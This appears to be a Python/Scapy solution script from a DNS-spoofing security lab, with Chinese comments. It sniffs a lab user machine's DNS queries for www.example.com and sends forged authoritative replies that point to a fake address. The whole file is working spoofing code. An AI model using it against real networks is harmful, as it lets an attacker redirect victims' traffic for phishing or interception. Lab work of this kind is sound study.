#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 - 本地 DNS 欺骗 Task 1：直接伪造应答发给用户机
--------------------------------------------------------
工作原理：
  攻击机在网桥上嗅探到 user(10.9.0.5) 发给本地 DNS(10.9.0.53) 的查询，
  立刻伪造一个"来自 10.9.0.53"的应答直接发给 user。
  只要伪造包比真正的应答先到，dig 就会接受它。
  注意：本任务只骗到用户机本身，不进 DNS 服务器缓存。
运行：sudo python3 spoof_dns_task1.py
"""
from scapy.all import *

IFACE   = "br-xxxxxxxxxxxx"   # 10.9.0.0/24 网桥接口名（用 ip -br addr 查）
FAKE_IP = "1.2.3.4"           # 想让用户看到的假 IP


def spoof_dns(pkt):
    # pkt 是 user -> 10.9.0.53:53 的查询包
    if DNS in pkt and pkt[DNS].qd is not None \
            and b"www.example.com" in pkt[DNS].qd.qname:
        print("[+] 嗅到查询: id=%d  %s:%d -> %s:%d"
              % (pkt[DNS].id, pkt[IP].src, pkt[UDP].sport,
                 pkt[IP].dst, pkt[UDP].dport))

        # 源/目的地址对调：冒充 DNS 服务器回给用户
        ip  = IP(src=pkt[IP].dst, dst=pkt[IP].src)
        udp = UDP(sport=53, dport=pkt[UDP].sport)

        # Answer 段：假的 A 记录
        ans = DNSRR(rrname=pkt[DNS].qd.qname, type="A",
                    ttl=259200, rdata=FAKE_IP)

        # DNS 头：id 必须与查询相同；qr=1 表示应答；aa=1 表示权威
        dns = DNS(id=pkt[DNS].id, aa=1, rd=0, qr=1,
                  qdcount=1, ancount=1, nscount=0, arcount=0,
                  qd=pkt[DNS].qd, an=ans)

        send(ip / udp / dns, verbose=0)
        print("[+] 已伪造应答 -> %s:%d  答案 %s"
              % (pkt[IP].src, pkt[UDP].sport, FAKE_IP))


# 只嗅探 user 发出的查询（不关心 DNS 服务器自己发出的查询）
sniff(iface=IFACE,
      filter="udp and src host 10.9.0.5 and dst port 53",
      prn=spoof_dns)
